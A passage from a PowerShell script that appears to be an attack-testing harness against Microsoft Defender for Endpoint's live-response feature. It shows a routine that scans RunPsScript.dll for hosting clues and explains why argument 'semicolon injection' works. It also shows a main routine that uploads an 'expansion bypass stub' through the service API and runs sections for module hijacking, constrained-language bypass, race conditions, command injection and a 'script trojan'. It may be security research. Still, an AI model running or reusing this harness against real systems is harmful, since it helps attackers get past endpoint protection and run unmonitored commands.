            Write-Output "  REG_VAL=$($_.Name)=$($_.Value)"
        }
    }
}
'@ -Must 'ETW_|SENSE_|PROV'

    # N.10 — RunPsScript.dll: COM interface / .NET hosting detection
    # Does RunPsScript.dll host CLR directly or use COM to invoke PowerShell?
    Run-B64 'N10_hosting_model' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

Write-Output "=== HOSTING_MODEL ==="
# Check for CLR hosting (loads .NET runtime directly)
$clrPatterns = @('CLRCreateInstance','CorBindToRuntime','ICLRRuntimeHost','ICLRMetaHost',
    'mscoree.dll','mscorlib','clr.dll','coreclr.dll','System.Management.Automation',
    'Microsoft.PowerShell','InitializeClrRuntime','HostPowerShell')
foreach ($p in $clrPatterns) {
    $m1 = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, $p, 'IgnoreCase')
    if ($m1.Count + $m2.Count -gt 0) { Write-Output "CLR=$p ($($m1.Count+$m2.Count)x)" }
}

# Check for COM hosting (uses CreateObject/CoCreateInstance)
$comPatterns = @('CoCreateInstance','CoInitialize','IDispatch','IUnknown',
    'CreateObject','WScript.Shell','Scripting.FileSystemObject',
    'CLSID','IID_','__uuidof')
foreach ($p in $comPatterns) {
    $m1 = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, $p, 'IgnoreCase')
    if ($m1.Count + $m2.Count -gt 0) { Write-Output "COM=$p ($($m1.Count+$m2.Count)x)" }
}

# Check for process creation (spawns powershell.exe externally)
$procPatterns = @('CreateProcessW','CreateProcessA','ShellExecuteW','ShellExecuteExW',
    'WinExec','ProcessStartInfo','powershell.exe','pwsh.exe',
    'cmd.exe /c','STARTUPINFO','PROCESS_INFORMATION')
foreach ($p in $procPatterns) {
    $m1 = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, $p, 'IgnoreCase')
    if ($m1.Count + $m2.Count -gt 0) { Write-Output "PROC=$p ($($m1.Count+$m2.Count)x)" }
}

# Determine hosting model
Write-Output "=== CONCLUSION ==="
$hasClr = [regex]::IsMatch($ascii + $utf16, 'CLRCreateInstance|ICLRRuntimeHost|System\.Management\.Automation', 'IgnoreCase')
$hasProc = [regex]::IsMatch($ascii + $utf16, 'CreateProcessW|powershell\.exe', 'IgnoreCase')
if ($hasClr -and -not $hasProc) { Write-Output "MODEL=CLR_HOSTED (loads PS runtime in-process)" }
elseif ($hasProc -and -not $hasClr) { Write-Output "MODEL=PROCESS_SPAWN (creates powershell.exe child)" }
elseif ($hasClr -and $hasProc) { Write-Output "MODEL=HYBRID (both CLR hosting and process spawn)" }
else { Write-Output "MODEL=UNKNOWN" }

# If process spawn: the command line construction is in native C/C++
# Args are concatenated unsanitized into the command string
# This is WHY semicolon injection works — native string concat, no PS escaping
Write-Output "=== IMPLICATION ==="
if ($hasProc) {
    Write-Output "ARGS_INJECTION_ROOT_CAUSE=Native string concatenation (C/C++ wcscat/swprintf)"
    Write-Output "NO_PS_ESCAPING=TRUE (args go directly into -Command string)"
}
'@ -Must 'HOSTING_MODEL|CONCLUSION'
}

# ============================================================
# MAIN
# ============================================================
function Main {
    Get-Token
    $Script:MachineId = Get-MachineId $PrimaryTarget
    if (-not $Script:MachineId) { Write-Host 'FATAL: Cannot resolve target'; return }

    if (-not $SkipUpload) {
        Write-Host "`n--- Ensuring executor_b64.ps1 in Library ---"
        $stubPath = "$PSScriptRoot\..\stubs\executor_b64.ps1"
        if (Test-Path $stubPath) {
            # Upload (will use OverrideIfExists)
            Ensure-Token
            $boundary = [Guid]::NewGuid().ToString()
            $fileContent = [IO.File]::ReadAllText($stubPath)
            $bodyLines = @("--$boundary", 'Content-Disposition: form-data; name="file"; filename="executor_b64.ps1"',
                'Content-Type: application/octet-stream', '', $fileContent, "--$boundary",
                'Content-Disposition: form-data; name="OverrideIfExists"', '', 'true',
                "--$boundary", 'Content-Disposition: form-data; name="Description"', '', 'expansion bypass stub', "--$boundary--")
            try {
                Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers @{Authorization="Bearer $($Script:Token)"} `
                    -Method POST -Body ($bodyLines -join "`r`n") -ContentType "multipart/form-data; boundary=$boundary" | Out-Null
                Write-Host '  executor_b64.ps1 uploaded'
            } catch { Write-Host "  Upload: $($_.Exception.Message)" }
        }
    }

    # Run all sections
    Test-SectionA   # RunPsScript.dll deep analysis
    Test-SectionB   # Module path hijacking
    Test-SectionC   # DataCollection hijacking
    Test-SectionD   # Local script execution bypass
    Test-SectionE   # Transcript mechanism
    Test-SectionF   # TOCTOU race
    Test-SectionG   # CLM bypass
    Test-SectionH   # Deep RE (PE exports, modules, config, DLL hijack)
    Test-SectionI   # Priority bypasses (wrapper inject, DC impersonate, symlinks, local exec)
    Test-SectionJ   # Execution flow chains (module autoload, transcript TOCTOU, GUID prediction, chcp hijack)
    Test-SectionK   # SEMICOLON INJECTION — zero-upload direct command execution
    Test-SectionL   # Module auto-load persistent hijack
    Test-SectionM   # DataCollection script trojan — hijack built-in commands
    Test-SectionN   # Deep binary RE: delay-load, ETL, CnC protocol, hosting model

    # Export results
    if (-not (Test-Path $ResultsDir)) { New-Item -ItemType Directory -Path $ResultsDir -Force | Out-Null }
    $ts = Get-Date -Format 'yyyyMMdd_HHmmss'
    $jsonPath = "$ResultsDir\expansion_bypass_$ts.json"
    $Script:Results | ConvertTo-Json -Depth 5 | Set-Content $jsonPath -Encoding UTF8
    Write-Host "`nResults: $jsonPath"

    # Summary
    Write-Host "`n============================================================"
    Write-Host 'SUMMARY'
    Write-Host '============================================================'
    $sections = @('A','B','C','D','E','F','G','H','I','J','K','L','M','N')
    $totalPass=0; $totalFail=0; $totalReject=0; $totalOther=0
    foreach ($s in $sections) {
        $tests = $Script:Results.Keys | Where-Object { $_ -match "^[${s}]" }
        $pass = ($tests | Where-Object { $Script:Results[$_].Status -in @('PASS','Succeeded') }).Count
        $fail = ($tests | Where-Object { $Script:Results[$_].Status -match 'FAIL|Failed' }).Count
        $reject = ($tests | Where-Object { $Script:Results[$_].Status -match 'REJECT|ACCEPTED' }).Count
        $other = $tests.Count - $pass - $fail - $reject
        $totalPass+=$pass; $totalFail+=$fail; $totalReject+=$reject; $totalOther+=$other
        $sName = @{A='RunPsScript.dll';B='Module Hijack';C='DataCollection';D='Local Exec';E='Transcript';F='TOCTOU';G='CLM Bypass';H='Deep RE';I='Priority Bypass';J='Flow Chains';K='Semicolon Inject';L='Module Persist';M='DC Trojan';N='Deep Binary RE'}[$s]
        Write-Host "$s ($sName): $($tests.Count) tests | Pass=$pass Fail=$fail API=$reject Other=$other"
    }
    Write-Host "TOTAL: $($Script:Results.Count) tests | Pass=$totalPass Fail=$totalFail API=$totalReject Other=$totalOther"
}

Main
